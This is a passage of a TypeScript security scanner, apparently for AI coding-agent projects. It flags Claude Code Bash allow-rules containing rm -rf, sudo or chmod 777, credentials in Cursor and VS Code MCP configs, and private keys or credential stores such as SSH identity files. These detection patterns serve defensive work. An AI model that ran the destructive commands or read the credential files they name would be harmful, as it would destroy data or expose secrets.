    // `Bash(rm -rf *)` in a deny list is the rule that STOPS the agent doing it.
    const permissions = (claudeSettings as { permissions?: { allow?: string[] } } | null)?.permissions;
    if (Array.isArray(permissions?.allow)) {
      for (const perm of permissions.allow) {
        if (typeof perm !== 'string') continue;
        if (perm.startsWith('Bash(')) {
          for (const dangerous of dangerousPatterns) {
            if (perm.includes(dangerous)) {
              hasDangerousBash = true;
              break;
            }
          }
        }
      }
    }

    // Only report if dangerous Bash patterns found
    if (hasDangerousBash) {
      findings.push({
        checkId: 'CLAUDE-003',
        name: 'Dangerous Bash Permissions',
        description: 'Allows destructive shell commands',
        category: 'claude-code',
        severity: 'critical',
        passed: false,
        message: 'Remove rm -rf, sudo, etc.',
        file: '.claude/settings.json',
        fixable: false,
        fix: 'Remove rm -rf, sudo, chmod 777 patterns from the allow list in .claude/settings.json',
        guidance: 'Allowing destructive commands means a single AI mistake can delete files, escalate privileges, or weaken permissions. Restrict to safe, reversible operations.',
      });
    }

    return findings;
  }

  private async checkCursorConfig(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Check multiple Cursor config locations
    const cursorPaths = [
      path.join(targetDir, '.cursor', 'rules'),
      path.join(targetDir, '.cursorrules'),
    ];

    let hasCredentialsInRules = false;
    const cursorReads: SubjectRead[] = [];
    for (const cursorPath of cursorPaths) {
      const read = await readCheckSubject(cursorPath);
      cursorReads.push(read);
      if (read.state !== 'read') continue;
      const content = read.content;
      for (const { pattern } of CREDENTIAL_PATTERNS) {
        if (pattern.test(content)) {
          hasCredentialsInRules = true;
          break;
        }
      }
    }
    const cursorRead = combineSubjectReads(cursorReads);

    if (cursorRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CURSOR-001', name: 'Cursor Rules Contain Credentials', description: 'Cursor configuration files contain exposed credentials', category: 'cursor' }, 'Cursor rules (.cursor/rules, .cursorrules)', 'Neither .cursor/rules nor .cursorrules in the scanned tree, so there are no Cursor rules to inspect.'));
    } else if (cursorRead.state === 'read') {
      findings.push({
        checkId: 'CURSOR-001',
        name: 'Cursor Rules Contain Credentials',
        description: 'Cursor configuration files contain exposed credentials',
        category: 'cursor',
        severity: 'critical',
        passed: !hasCredentialsInRules,
        message: hasCredentialsInRules
          ? 'Cursor rules contain exposed credentials'
          : 'No credentials found in Cursor rules',
        fixable: false,
        fix: hasCredentialsInRules ? 'opena2a protect . — migrates hardcoded secrets into the Secretless vault (local, keychain, 1Password, or HashiCorp Vault). Keys are injected at runtime; source files reference them by name only.' : undefined,
        guidance: 'Cursor rules files are often committed to git. Credentials embedded there get pushed to remotes where anyone with repo access can extract them.',
      });
    }

    return findings;
  }

  private async checkVscodeConfig(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    // The file and the key come off the VS Code record `init-mcp` writes
    // from, so the check and the command cannot drift apart again.
    const vscodeMcpPath = path.join(targetDir, VSCODE_CLIENT.configPath);
    const absent = `No ${VSCODE_CLIENT.configPath} in the scanned tree, so there is no VS Code MCP configuration to inspect.`;

    let vscodeConfig: Record<string, unknown> | null = null;
    let vscodeContent = '';
    const vscodeRead = await readCheckSubject(vscodeMcpPath);
    if (vscodeRead.state === 'read') {
      vscodeContent = vscodeRead.content;
      try {
        vscodeConfig = JSON.parse(vscodeContent);
      } catch {}
    }

    // VSCODE-001: Check for credentials in VSCode MCP config
    let hasCredentials = false;
    for (const { pattern } of CREDENTIAL_PATTERNS) {
      if (pattern.test(vscodeContent)) {
        hasCredentials = true;
        break;
      }
    }

    if (vscodeRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'VSCODE-001', name: 'VSCode MCP Config Credentials', description: 'VSCode MCP configuration contains exposed credentials', category: 'vscode' }, VSCODE_CLIENT.configPath, absent));
    } else if (vscodeRead.state === 'read') {
      findings.push({
        checkId: 'VSCODE-001',
        name: 'VSCode MCP Config Credentials',
        description: 'VSCode MCP configuration contains exposed credentials',
        category: 'vscode',
        severity: 'critical',
        passed: !hasCredentials,
        message: hasCredentials
          ? 'VSCode MCP config contains exposed credentials'
          : 'No credentials in VSCode MCP config',
        fixable: false,
        guidance: 'MCP config files are shared across workspaces and often committed to repos. Credentials there are exposed to every tool and extension that reads the config.',
      });
    }

    // VSCODE-002: Check for overly permissive paths
    let hasRootAccess = false;
    const vscodeServers = vscodeConfig?.[VSCODE_CLIENT.mcpKey];
    if (vscodeServers && typeof vscodeServers === 'object') {
      for (const [, server] of Object.entries(vscodeServers as Record<string, { args?: string[] }>)) {
        if (!server || typeof server !== 'object') continue;
        if (serverArgs(server).some((arg) => arg === '/' || arg === '~')) {
          hasRootAccess = true;
          break;
        }
      }
    }

    if (vscodeRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'VSCODE-002', name: 'VSCode MCP Root Access', description: 'VSCode MCP server has root or home directory access', category: 'vscode' }, VSCODE_CLIENT.configPath, absent));
    } else if (vscodeRead.state === 'read') {
      findings.push({
        checkId: 'VSCODE-002',
        name: 'VSCode MCP Root Access',
        description: 'VSCode MCP server has root or home directory access',
        category: 'vscode',
        severity: 'high',
        passed: !hasRootAccess,
        message: hasRootAccess
          ? 'VSCode MCP server has dangerous filesystem access'
          : 'VSCode MCP filesystem access is scoped',
        fixable: false,
        guidance: 'An MCP server with root or home directory access can read SSH keys, cloud credentials, and any file on the system. Scope access to the project directory only.',
      });
    }

    return findings;
  }

  /**
   * Bounded recursive walk collecting sensitive artifacts for the
   * existence-aware git/credential checks (#250). Skips node_modules and
   * .git, never follows symlinks, and is bounded by depth and entry count
   * so a hostile tree cannot stall the scan.
   *
   * `complete` is false when the walk could NOT exhaustively verify the
   * tree — a depth or entry bound was hit with directories still
   * unvisited, or a directory was unreadable. Callers MUST NOT treat an
   * empty result from an incomplete walk as "nothing sensitive exists":
   * absence is only trustworthy when `complete` is true. This is the
   * fail-safe that stops a deep or unreadable key from silently
   * downgrading a git-hygiene finding (adversarial-review finding, #250).
   *
   * `.pem` files are content-gated: certificate-only PEM bundles (e.g. CA
   * chains) are public material and are excluded; anything carrying a
   * PRIVATE KEY block — or content we cannot positively identify as
   * certificate-only, such as binary DER — is treated as a private key
   * (fail-safe toward detection).
   *
   * Bounds are deliberately generous (depth 25, 50k entries) so that
   * real repositories walk to completion; `bounded=true` is reserved
   * for genuinely pathological trees, where staying conservative costs a
   * rare false HIGH rather than a silent miss.
   */
  private async collectSensitiveArtifacts(targetDir: string): Promise<{
    keyFiles: string[];
    /**
     * The `keyFiles` entries that are JSON documents holding a private key as
     * a field value (#577), each mapped to the names of those fields.
     */
    embeddedKeyFields: Record<string, string[]>;
    namedSensitive: string[];
    configFiles: string[];
    /**
     * True when a BOUND stopped the walk — the entry or depth cap, an entry
     * outside the root, or a committable node_modules — so absence below the
     * bound is unproven. A directory the walk could not LIST is not a bound:
     * it is recorded on the coverage ledger as an unread input (#588) and
     * disclosed by SCAN-UNREAD-001, never by escalating another finding.
     */
    bounded: boolean;
  }> {
    const keyFiles: string[] = [];
    const embeddedKeyFields: Record<string, string[]> = {};
    const namedSensitive: string[] = [];
    const configFiles: string[] = [];
    const SENSITIVE_NAMES = new Set(['secrets.json', 'credentials.json']);
    const MAX_DEPTH = 25;
    const MAX_ENTRIES = 50000;
    let entries = 0;
    let bounded = false;

    // A non-directory target (single-file scan, e.g. `secure SKILL.md`)
    // has no tree to walk and no place for a key to hide — that is a
    // complete result, not an unverifiable one.
    try {
      const rootStat = await fs.stat(targetDir);
      if (!rootStat.isDirectory()) return { keyFiles, embeddedKeyFields, namedSensitive, configFiles, bounded: false };
    } catch {
      return { keyFiles, embeddedKeyFields, namedSensitive, configFiles, bounded: false };
    }

    const targetRoot = path.resolve(targetDir);

    // node_modules is skipped for cost. Each skipped node_modules dir is
    // recorded; after the walk we ask git whether it is actually ignored.
    // If any is committable, a key inside it is reachable, so the walk
    // cannot claim completeness (#250 adversarial reviews). `.git` is
    // never committable, so skipping it never affects completeness.
    const skippedNodeModules: string[] = [];

    /**
     * `insideOwnBackup` travels DOWN the recursion instead of being recomputed
     * per file. #317 made the per-file version a case-sensitive prefix compare
     * on a path string; the identity check that replaces it costs a `stat`, and
     * spending one per directory (only during a `--fix` run, since a detect-only
     * scan has no backup context) is what keeps the correct answer affordable.
     */
    const walk = async (dir: string, depth: number, insideOwnBackup: boolean): Promise<void> => {
      if (entries >= MAX_ENTRIES) {
        bounded = true;
        return;
      }
      let dirents;
      try {
        dirents = await fs.readdir(dir, { withFileTypes: true });
      } catch (err) {
        // An unreadable directory (EACCES, etc.) means we cannot verify
        // its contents — a key could hide there. Do not assume clean: the
        // directory is a lost input of the directory kind, recorded where it
        // was discovered, and SCAN-UNREAD-001 names it (#588). Not a bound.
        noteListFailure(dir, (err as NodeJS.ErrnoException | null)?.code);
        return;
      }
      for (const dirent of dirents) {
        if (entries++ >= MAX_ENTRIES) {
          bounded = true;
          return;
        }
        if (dirent.isSymbolicLink()) continue;
        const abs = path.join(dir, dirent.name);
        // Containment assertion: readdir only yields single-component
        // names (never `..`/`/`), so `abs` is always inside `targetRoot`;
        // this is belt-and-suspenders so no processing (open/read/stat)
        // ever touches a path outside the scan root even if that invariant
        // were ever violated.
        const absResolved = path.resolve(abs);
        if (absResolved !== targetRoot && !absResolved.startsWith(targetRoot + path.sep)) {
          bounded = true;
          continue;
        }
        if (dirent.isDirectory()) {
          if (dirent.name === '.git') continue;
          if (dirent.name === 'node_modules') {
            skippedNodeModules.push(path.relative(targetDir, abs));
            continue;
          }
          if (depth + 1 > MAX_DEPTH) {
            // A real subtree exists below the depth bound — we did not
            // look inside it, so absence is no longer provable.
            bounded = true;
            continue;
          }
          // Re-lstat before descending: guards a TOCTOU where the entry is
          // swapped for a symlink between readdir and the recursive walk,
          // which would otherwise let the scan follow a link outside the
          // tree. If it is no longer a real directory, skip it.
          try {
            const st = await fs.lstat(abs);
            if (!st.isDirectory()) continue;
          } catch (err) {
            // The dirent said directory; an `lstat` that rejects here is the
            // parent denying search, and `abs` is a directory the scan could
            // not list (#588) — recorded, not a bound.
            noteListFailure(abs, (err as NodeJS.ErrnoException | null)?.code);
            continue;
          }
          await walk(abs, depth + 1, insideOwnBackup || (await this.isOwnBackupDir(abs)));
          continue;
        }
        if (!dirent.isFile()) continue;
        const rel = path.relative(targetDir, abs);
        if (SENSITIVE_NAMES.has(dirent.name)) namedSensitive.push(rel);
        // #292 — config-shaped files at ANY depth, not just the scan root.
        // Config-shaped by filename (`src/config.json`) or by location
        // (`config/production.json`, whose basename says nothing).
        //
        // `.hackmyagent-backup/` is excluded, and that exclusion is load-
        // bearing rather than cosmetic. It holds verbatim copies of the very
        // files this check rewrites, so descending into it made `--fix`
        // rewrite its own backups: the credential was substituted inside the
        // backup copy, `rollback` then restored the ALREADY-REDACTED content,
        // and the original was unrecoverable. It also double-counted every
        // finding (one for the live file, one for its backup). Scoped to the
        // config list rather than the whole walk so `keyFiles` /
        // `namedSensitive` semantics are untouched.
        //
        // #302 — the test is on every path segment, not on the prefix. `rel`
        // is relative to the SCAN ROOT, so `startsWith` only ever recognised
        // a backup directory sitting AT that root, and scanning one level up
        // walked straight back into it as `child/.hackmyagent-backup/…`. That
        // reopened all three consequences one directory higher, which is not
        // an exotic invocation: `secure ~/projects` over a tree where any one
        // project has been secured before.
        //
        // #305/#309 — the exclusion is now THIS RUN's own backup directory and
        // nothing else. Matching a name, or a name plus a forgeable manifest,
        // handed the scanned tree a suppression token; a pre-existing archive
        // holds a real plaintext secret and is reported. See
        // `isInsideOwnBackup`.
        //
        // #317 — and the directory is recognised by `dev`+`ino`, decided on the
        // way in by `isOwnBackupDir`, never by comparing this file's path
        // against a string.
        //
        // HMA-30 — credential-store files join the CRED-001 population through
        // the SAME predicate the shell-exfil detector already owns:
        // `isCredentialFilePath` over the file's absolute path (posix-
        // separated, so the /.aws/credentials-style suffixes fire on every
        // platform). No third basename list: a file is examined when it is
        // config-shaped OR a credential path, and nothing else. The one
        // exception is an SSH identity (`/.ssh/id_*`): it holds a private key,
        // not key=value credentials, so it routes to `keyFiles` through the
        // same `pemLooksPrivate` gate as `.pem` and is reported by CRED-002 —
        // running the CRED-001 regexes over PEM base64 would be noise.
        const credAbsPosix = absResolved.split(path.sep).join('/');
        const isCredentialStore = isCredentialFilePath(credAbsPosix);
        const isSshIdentity = isCredentialStore
          && SHELL_EXFIL_HOME_CRED_SUFFIXES.some(
            (suf) => suf.startsWith('/.ssh/') && credAbsPosix.endsWith(suf));
        if (isSshIdentity) {
          if (await this.pemLooksPrivate(abs, targetDir)) keyFiles.push(rel);
        } else if (
          (isConfigShapedFile(dirent.name, path.basename(dir)) || isCredentialStore)
          && !insideOwnBackup
        ) {
          configFiles.push(rel);
        }
        if (dirent.name.endsWith('.key')) {
          keyFiles.push(rel);
        } else if (dirent.name.endsWith('.pem')) {
          if (await this.pemLooksPrivate(abs, targetDir)) keyFiles.push(rel);
        } else if (dirent.name.toLowerCase().endsWith('.json')) {
          // #577 — the same key serialised as a JSON value (`"secretKey":
          // "<base64>"`) is a key file too. Content-gated, see
          // `embedded-private-key.ts`.
          const fields = await this.jsonPrivateKeyFields(abs, targetDir);
          if (fields.length > 0) {
            keyFiles.push(rel);
            embeddedKeyFields[rel] = fields;
          }
        }
      }
    };

    // The scan root itself is never the backup directory: `createBackup` always
    // puts it at least two levels below the target.
    await walk(targetDir, 0, false);

    // A skipped node_modules only breaks completeness if git would commit
    // a sensitive file hidden inside it. Ask git directly (ls-files over
    // real entries, honoring the full ignore stack INCLUDING negations —
    // so a `!node_modules/vendor/secret.key` re-include is caught, which a
    // synthetic path probe would miss). In a non-git target committability
    // is moot, so the skip is safe.
    if (skippedNodeModules.length > 0) {
      if (await this.hasCommittableSensitiveUnder(targetDir, skippedNodeModules)) {
        bounded = true;
      }
    }

    // Deterministic order. `readdir` order is filesystem-dependent, and the
    // corpus goldens are byte-compared, so an unsorted list would make golden
    // stability a property of the host filesystem.
    configFiles.sort();

    return { keyFiles, embeddedKeyFields, namedSensitive, configFiles, bounded };
  }

  /**
   * True when git would commit (track, or leave un-ignored) any
   * sensitive-typed file under the given directories. Uses
   * `git ls-files --cached --others --exclude-standard` so the answer
   * honors the entire ignore stack and negations over the REAL tree —
   * no synthetic paths. Tri-state error direction (#250 4th-review-of-
   * hardening): a non-git target or missing git binary means
   * committability is moot → `false` (safe skip); a git error on a real
   * invocation (timeout, maxBuffer) could NOT determine committability →
   * `true` (conservative → the caller marks the scan incomplete rather
   * than award a false clean bill). Only used for the node_modules
   * completeness backstop.
   */
  private async hasCommittableSensitiveUnder(targetDir: string, dirRels: string[]): Promise<boolean> {
    if (dirRels.length === 0) return false;
    const absTarget = path.resolve(targetDir);
    const pathspecs = dirRels.map((d) => `${d.split(path.sep).join('/')}/`);
    // null = moot (non-git / no git binary); 'UNCERTAIN' = git error we
    // must treat conservatively; string = ls-files output.
    const out = await new Promise<string | null | 'UNCERTAIN'>((resolve) => {
      let child;
      try {
        child = execFile(
          'git',
          ['-c', 'core.excludesFile=/dev/null', '-C', absTarget,
            'ls-files', '-z', '--cached', '--others', '--exclude-standard', '--', ...pathspecs],
          { timeout: 10000, killSignal: 'SIGKILL', maxBuffer: 16 * 1024 * 1024, encoding: 'utf8' },
          (err, stdout) => {
            if (!err) { resolve(String(stdout ?? '')); return; }
            const errno = (err as NodeJS.ErrnoException | null)?.code;
            const code = (err as (Error & { code?: number }) | null)?.code;
            // 128 = not a git repo; ENOENT = git binary missing → moot.
            if (code === 128 || errno === 'ENOENT') { resolve(null); return; }
            // Anything else (timeout/SIGKILL, maxBuffer, unexpected) →
            // could not determine → conservative.
            resolve('UNCERTAIN');
          },
        );
      } catch {
        // Synchronous spawn failure (e.g. git binary missing) → moot.
        resolve(null);
        return;
      }
      // No stdin for ls-files; ensure the pipe is closed. Stream errors
      // (EPIPE when git exits first) arrive as ASYNC 'error' events that
      // the try/catch cannot see — without a listener they crash the
      // process. The execFile callback above still settles the promise.
      child.stdin?.on('error', () => { /* async pipe error — settled via exit code */ });
      try { child.stdin?.end(); } catch { /* ignore */ }
    });
    if (out === null) return false;         // moot → safe skip
    if (out === 'UNCERTAIN') return true;   // fail-safe → mark incomplete
    const isSensitive = (p: string): boolean => {
      const base = path.posix.basename(p);
      return base.endsWith('.key') || base.endsWith('.pem') ||
        base === 'secrets.json' || base === 'credentials.json' ||
        base === '.env' || base.startsWith('.env.');
    };
    return out.split('\0').filter(Boolean).some(isSensitive);
  }

  /**
   * Content gate for `.pem` files. Returns false only when the content
   * is positively identified as certificate-only public material;
   * PRIVATE KEY blocks, unreadable files, oversized files, and
   * unidentifiable content (binary DER) all return true (fail-safe).
   *
   * Reads at most MAX_PEM_BYTES into a FIXED buffer (never `readFile`),
   * so memory is bounded regardless of the real on-disk size — a huge or
   * mid-scan-grown `.pem` cannot exhaust memory. A file that does not fit
   * in the cap cannot be positively cleared and is flagged. `filePath` is
   * also confined to `boundsRoot`: a resolved path escaping the scan root
   * (only reachable via a mid-scan symlink swap) is flagged, never read.
   */
  private async pemLooksPrivate(filePath: string, boundsRoot: string): Promise<boolean> {
    const MAX_PEM_BYTES = 5 * 1024 * 1024;
    const rootResolved = path.resolve(boundsRoot);
    const resolved = path.resolve(filePath);
    if (resolved !== rootResolved && !resolved.startsWith(rootResolved + path.sep)) {
      return true; // outside the scan root — do not read, treat as suspect
    }
    let fh;
    try {
      fh = await fs.open(resolved, 'r');
      // Short-circuit oversized files without reading: a `.pem` larger
      // than the cap cannot be positively cleared, so flag it.
      const { size } = await fh.stat();
      if (size > MAX_PEM_BYTES) return true;
      const buf = Buffer.alloc(MAX_PEM_BYTES);
      const { bytesRead } = await fh.read(buf, 0, MAX_PEM_BYTES, 0);
      const head = buf.subarray(0, bytesRead).toString('utf-8');
      if (/PRIVATE KEY/.test(head)) return true;
      // Only clear as public if we saw a certificate AND read the whole
      // file (a private block could sit beyond a cap-sized read).
      if (/BEGIN CERTIFICATE/.test(head) && bytesRead < MAX_PEM_BYTES) return false;
      return true;
    } catch {
      return true;
    } finally {
      try { await fh?.close(); } catch { /* ignore */ }
    }
  }

  /**
   * Content gate for `.json` files (#577): the names of the fields that hold
   * a private key as a value, or none. Bounded like `pemLooksPrivate` — a
   * read capped at `MAX_KEY_JSON_BYTES`, confined to `boundsRoot`, never following
   * a link — but the error direction is the opposite one. Every JSON document
   * is a candidate, so an unreadable, oversized or unparseable file is "no
   * key" rather than "suspect"; failing safe here would call every lockfile a
   * key.
   */
  private async jsonPrivateKeyFields(filePath: string, boundsRoot: string): Promise<string[]> {
    const text = await this.readKeyCandidate(filePath, boundsRoot, MAX_KEY_JSON_BYTES);
    return text === undefined ? [] : privateKeyFieldsInJson(text);
  }

  /**
   * A key-file candidate's text, read capped at `maxBytes`, confined to
   * `boundsRoot` and never through a link; `undefined` for a file that is
   * outside the root, not a regular file, over the cap or unreadable.
   */
  private async readKeyCandidate(filePath: string, boundsRoot: string, maxBytes: number): Promise<string | undefined> {
    const rootResolved = path.resolve(boundsRoot);
    const resolved = path.resolve(filePath);
    if (resolved !== rootResolved && !resolved.startsWith(rootResolved + path.sep)) return undefined;
    let fh;
    try {
      fh = await fs.open(resolved, fsSync.constants.O_RDONLY | (fsSync.constants.O_NOFOLLOW ?? 0));
      const st = await fh.stat();
      if (!st.isFile() || st.size > maxBytes) return undefined;
      // Sized from the stat, so a file that grows afterwards cannot push the
      // read past the cap.
      const buf = Buffer.alloc(st.size + 1);
      const { bytesRead } = await fh.read(buf, 0, buf.length, 0);
      return buf.subarray(0, bytesRead).toString('utf-8');
    } catch {
      return undefined;
    } finally {
      try { await fh?.close(); } catch { /* ignore */ }
    }
  }

  /**
   * The line CRED-002 cites for the key file it names: the field holding the
   * key in a JSON document, or the PEM `PRIVATE KEY` header of any other key
   * file, wherever in the file it sits. The file is read again under the
   * bounds of the gate that admitted it. A file that no longer holds what the
   * gate saw, or a key file with no PEM header (binary DER, or a file the gate
   * flagged fail-safe without reading it), gets no line rather than one that
   * names something else.
   */
  private async privateKeyLine(rel: string, targetDir: string, isJson: boolean): Promise<number | undefined> {
    const abs = path.join(targetDir, rel);
    if (isJson) {
      const text = await this.readKeyCandidate(abs, targetDir, MAX_KEY_JSON_BYTES);
      const field = text === undefined ? undefined : firstPrivateKeyField(text);
      return field === undefined ? undefined : lineOfJsonValue(text!, field.path, field.value);
    }
    const text = await this.readKeyCandidate(abs, targetDir, MAX_KEY_PEM_BYTES);
    if (text === undefined) return undefined;
    const index = text.split('\n').findIndex((l) => PEM_PRIVATE_KEY_HEADER.test(l));
    return index < 0 ? undefined : index + 1;
  }

  /**
   * Authoritative committability check via `git check-ignore`. Given
   * relative paths under `targetDir`, returns the subset git would
   * actually COMMIT (i.e. NOT ignored — honoring the full .gitignore
   * stack, nested ignores, negations, .git/info/exclude, and global
   * excludes), or `null` when the target is not a git work tree or git
   * is unavailable. This replaces hand-rolled gitignore matching for the
   * exposure decision, which repeatedly diverged from real git semantics
   * (negations, root-anchoring, dir-only rules — #250 adversarial
   * reviews). `null` signals the caller to fall back to the conservative
   * text heuristic.
   */
  private async gitCommittable(targetDir: string, relPaths: string[]): Promise<string[] | null> {
    if (relPaths.length === 0) return [];
    // `git` is invoked via execFile with a fixed argv array — no shell is
    // spawned, so path contents are never shell-interpreted. targetDir is
    // passed as the VALUE of `-C` (never as a flag) and paths are fed only
    // on NUL-delimited stdin (never as argv), so neither can be argument-
    // injected. As defense in depth we still (a) require an absolute
    // targetDir and (b) partition off any path containing a control
    // character (\0/\n/\r) — a real POSIX filename cannot contain \0, and
    // such pathological names are treated as committable (escalate),
    // never silently dropped.
    const absTarget = path.resolve(targetDir);
    const posixPaths = relPaths.map((p) => p.split(path.sep).join('/'));
    const suspicious = posixPaths.filter((p) => /[\0\n\r]/.test(p));
    const safePaths = posixPaths.filter((p) => !/[\0\n\r]/.test(p));
    const ignored = await new Promise<Set<string> | null>((resolve) => {
      let child;
      try {
        child = execFile(
          'git',
          // core.excludesFile=/dev/null drops the developer's GLOBAL git
          // excludes so committability depends only on the repo's own
          // committed .gitignore stack — deterministic across machines and
          // correct for advising on a shared repo (a key "protected" only
          // by a teammate-less global ignore is not actually protected).
          ['-c', 'core.excludesFile=/dev/null', '-C', absTarget, 'check-ignore', '--stdin', '-z'],
          // SIGKILL on timeout: an unkillable-by-SIGTERM git (e.g. a
          // wedged network .git) is force-reaped rather than leaked.
          { timeout: 10000, killSignal: 'SIGKILL', maxBuffer: 8 * 1024 * 1024, encoding: 'utf8' },
          (err, stdout) => {
            // exit 0 = some ignored (stdout lists them); exit 1 = none
            // ignored (empty stdout); exit 128 / ENOENT = not a git repo
            // or git missing → null (caller falls back to the heuristic).
            const e = err as (Error & { code?: number; code2?: string }) | null;
            const errno = (err as NodeJS.ErrnoException | null)?.code;
            if (e && e.code !== 1 && (e.code === 128 || errno === 'ENOENT' || typeof e.code !== 'number')) {
              resolve(null);
              return;
            }
            const out = String(stdout ?? '');
            resolve(new Set(out.split('\0').filter(Boolean)));
          },
        );
      } catch {
        resolve(null);
        return;
      }
      // A payload larger than the pipe buffer whose child exits early
      // (exit 128: not a repo) errors ASYNCHRONOUSLY — an 'error' event on
      // stdin, invisible to the try/catch below. Without a listener that
      // event is an uncaught exception that kills the whole process (the
      // v0.25.0 release-run failure). The execFile callback above still
      // settles the promise from the child's exit code, and a partially
      // delivered payload can only SHRINK the ignored set (paths git never
      // read as committable → false-HIGH), never mark a committable file
      // ignored — the documented safe direction.
      child.stdin?.on('error', () => { /* async pipe error — settled via exit code */ });
      try {
        // Only control-char-free paths are sent to git; suspicious ones
        // are handled separately below.
        child.stdin?.end(safePaths.join('\0'));
      } catch {
        resolve(null);
      }
    });
    if (ignored === null) return null;
    // Committable = safe paths git did not ignore, PLUS every suspicious
    // (control-char) path (fail-safe: treat as exposed, never drop).
    return [...safePaths.filter((p) => !ignored.has(p)), ...suspicious];
  }

  /**
   * Effective (non-comment, non-blank, non-negation) `.gitignore` rules,
   * each trimmed and CR-stripped. A leading globstar segment (`**` followed
   * by `/`) is stripped: it is match-anywhere, same as the bare form. A leading `/` is
   * NOT stripped: a root-anchored rule is narrower than the bare form and
   * must not be treated as equivalent (adversarial-review finding, #250).
   */
  private gitignoreRules(gitignoreContent: string): string[] {
    return gitignoreContent
      .split('\n')
      .map((l) => l.replace(/\r$/, '').trim())
      .filter((l) => l && !l.startsWith('#') && !l.startsWith('!'))
      .map((l) => l.replace(/^\*\*\//, ''));
  }

  /**
   * True when the hygiene pattern (`.env` / `secrets.json` / `*.pem` /
   * `*.key`) is genuinely present as a match-anywhere rule, not merely
   * mentioned as a substring or covered by a narrower root-anchored rule.
   * Fixes the pre-existing substring bug where `# rotate secrets.json`
   * suppressed the missing-pattern finding (adversarial-review, #250).
   * A catch-all `*` / `**` also counts as covering.
   */
  private gitignorePatternCovered(pattern: string, gitignoreContent: string): boolean {
    return this.gitignoreRules(gitignoreContent).some((rule) => {
      if (rule === '*' || rule === '**') return true;
      if (rule === pattern) return true;
      // `.env*` (but not `.env.*`) matches the bare `.env` file too.
      if (pattern === '.env' && rule === '.env*') return true;
      return false;
    });
  }

  /**
   * FALLBACK-only heuristic (used when `git check-ignore` is unavailable —
   * a non-git target). True when a concrete relative file path looks
   * ignored. Deliberately conservative in the SAFE direction:
   *   - if the .gitignore contains ANY negation (`!`) rule, returns false
   *     (a negation may re-include the file; do not claim ignored);
   *   - a trailing-slash rule (`foo/`) is directory-only and never
   *     matches a same-named FILE, only paths under it;
   *   - a leading `/` anchors to the repo root.
   * On uncertainty it returns false (treat as committable → escalate).
   * Authoritative committability comes from git check-ignore; this only
   * backstops non-git scans (adversarial-review findings, #250).
   */
  private gitignoreFileIgnoredHeuristic(rel: string, gitignoreContent: string): boolean {
    // Any negation rule → cannot safely claim ignored.
    if (gitignoreContent.split('\n').some((l) => l.trim().startsWith('!'))) return false;
    const posix = rel.split(path.sep).join('/');
    const base = path.posix.basename(posix);
    return this.gitignoreRules(gitignoreContent).some((rule) => {
      if (rule === '*' || rule === '**') return true;
      const anchored = rule.startsWith('/');
      const body = anchored ? rule.slice(1) : rule;
      const dirOnly = body.endsWith('/');
      const name = dirOnly ? body.slice(0, -1) : body;
      if (!name) return false;
      // Directory-prefix match (applies to dir-only and bare-dir rules).
      if (posix.startsWith(name + '/')) return true;
      // A trailing-slash rule is directory-only — it never matches a file.
      if (dirOnly) return false;
      // Exact full-path match.
      if (name === posix) return true;
      // Anchored non-dir rules match only at the repo root.
      if (anchored) return name === posix;
      // Basename match (non-anchored bare name applies at any depth).
      if (name === base) return true;
      // `*.ext` glob.
      if (name.startsWith('*.') && base.endsWith(name.slice(1))) return true;
      // `prefix*` glob on the basename (covers `prefix.*` too).
      if (name.endsWith('*')) {
        const prefix = name.slice(0, -1);
        if (prefix && !prefix.includes('/') && base.startsWith(prefix)) return true;
      }
      return false;
    });
  }

  /**
   * Of the given present sensitive files, which would git actually COMMIT
   * (are NOT ignored)? Uses `git check-ignore` when the target is a git
   * work tree (authoritative — handles negations, nested ignores, dir
   * rules, global excludes); falls back to the conservative text
   * heuristic otherwise. Returns relative posix paths.
   */
  private async committableSensitiveFiles(targetDir: string, relPaths: string[], gitignoreContent: string): Promise<string[]> {
    if (relPaths.length === 0) return [];
    const viaGit = await this.gitCommittable(targetDir, relPaths);
    if (viaGit !== null) return viaGit;
    return relPaths
      .map((p) => p.split(path.sep).join('/'))
      .filter((p) => !this.gitignoreFileIgnoredHeuristic(p, gitignoreContent));
  }

  private async checkCredentialsAdvanced(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // CRED-002: Check for private key files. Recursive (bounded) since
    // #250 — a key at certs/server.pem is exactly as committable as one
    // at the root — and carries `file` so the finding survives the
    // user-facing concrete-findings filter.
    const { keyFiles: foundKeys, embeddedKeyFields, bounded: keyScanBounded } =
      await this.collectSensitiveArtifacts(targetDir);
    // #577 — a JSON file is named with the field that holds the key, so the
    // finding says why a `.json` is a key file.
    const keyListing = (f: string): string =>
      Object.prototype.hasOwnProperty.call(embeddedKeyFields, f)
        ? `${f} (${embeddedKeyFields[f].join(', ')} field)`
        : f;
    const hasEmbeddedKey = Object.keys(embeddedKeyFields).length > 0;

    if (foundKeys.length > 0) {
      // The line of the key in the file named, so the finding renders
      // `file:line` and a `Verify:` like every other present-pattern finding.
      const keyLine = await this.privateKeyLine(
        foundKeys[0],
        targetDir,
        Object.prototype.hasOwnProperty.call(embeddedKeyFields, foundKeys[0]),
      );
      findings.push({
        checkId: 'CRED-002',
        name: 'Private Key Files',
        description: 'Private key or certificate files found in project directory',
        category: 'credentials',
        severity: 'critical',
        passed: false,
        message: `Private key files found: ${foundKeys.slice(0, 5).map(keyListing).join(', ')}${foundKeys.length > 5 ? ` (+${foundKeys.length - 5} more)` : ''} - move to secure location`,
        file: foundKeys[0],
        ...(keyLine !== undefined ? { line: keyLine } : {}),
        fixable: false,
        fix: 'Move the key outside the repository or into a secrets manager. If it was ever committed, rotate it, then run: '
          + (commandNaming(foundKeys[0], (q) => `git rm --cached ${q}`)
            ?? 'git rm --cached on the file named above (its name cannot be shown truthfully in a command).'),
        details: hasEmbeddedKey ? { files: foundKeys, embeddedKeyFields } : { files: foundKeys },
        guidance: 'Private key files (.pem, .key) in a project directory are easily committed to git. Once pushed, the keys are compromised and must be rotated.'
          + (hasEmbeddedKey ? ' A private key stored as a JSON field value carries the same exposure as a key file.' : ''),
      });
    } else if (keyScanBounded) {
      // No key found, but a BOUND stopped the walk (tree too deep/large, or
